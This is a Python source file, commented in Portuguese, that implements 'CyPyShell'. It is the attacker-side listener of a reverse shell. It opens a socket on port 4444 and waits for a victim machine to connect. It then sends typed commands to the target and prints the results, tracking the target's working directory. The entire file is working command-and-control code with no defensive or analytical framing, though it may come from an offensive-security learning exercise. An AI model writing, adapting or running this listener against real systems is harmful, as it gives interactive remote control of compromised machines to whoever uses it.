import socket


class Listener:
    def __init__(self, ip, port):
        # ... (Inicialização do Listener permanece igual) ...
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((ip, port))
        listener.listen(0)
        print(f"[*] Aguardando conexões em {ip}:{port}...")
        self.connection, address = listener.accept()
        print(f"[+] Conexão Estabelecida com {address[0]}!")

    def execute_remotely(self, command):
        if command == 'quit':
            self.connection.send(command.encode())
            self.connection.close()
            exit()

        # 1. Envia o comando
        self.connection.send(command.encode())

        # 2. Recebe a resposta completa (Resultado + Novo Diretório)
        full_response = b""
        while True:
            data = self.connection.recv(1024)
            full_response += data
            # Como a resposta contém o delimitador [SEP], podemos parar de receber
            if b'[SEP]' in data:
                break

        # 3. Parsing da Resposta
        delimiter = b'[SEP]'

        # Divide a string nos dois pedaços
        result, new_dir = full_response.split(delimiter, 1)

        # Decodifica e imprime o resultado do comando
        print(result.decode('latin-1', errors='ignore'))

        # Retorna o novo diretório para atualizar o prompt
        return new_dir.decode()

    def run(self):
        # Recebe o diretório inicial
        initial_payload = self.connection.recv(1024)
        initial_dir = initial_payload.decode('latin-1', errors='ignore')

        current_dir = initial_dir  # Armazena o diretório de trabalho atual

        while True:
            try:
                # O prompt agora mostra o diretório atual do alvo
                command = input(f"CyPyShell@{current_dir}> ")

                if command == 'quit':
                    self.connection.send(command.encode())
                    self.connection.close()
                    break

                # Executa e obtém o novo diretório do alvo
                new_dir = self.execute_remotely(command)

                # Atualiza o estado local do Listener
                current_dir = new_dir

            except Exception as e:
                print(f"\n[-] Conexão perdida: {e}")
                break

        print("[*] Encerrando Listener.")


if __name__ == "__main__":
    my_listener = Listener("0.0.0.0", 4444)
    my_listener.run()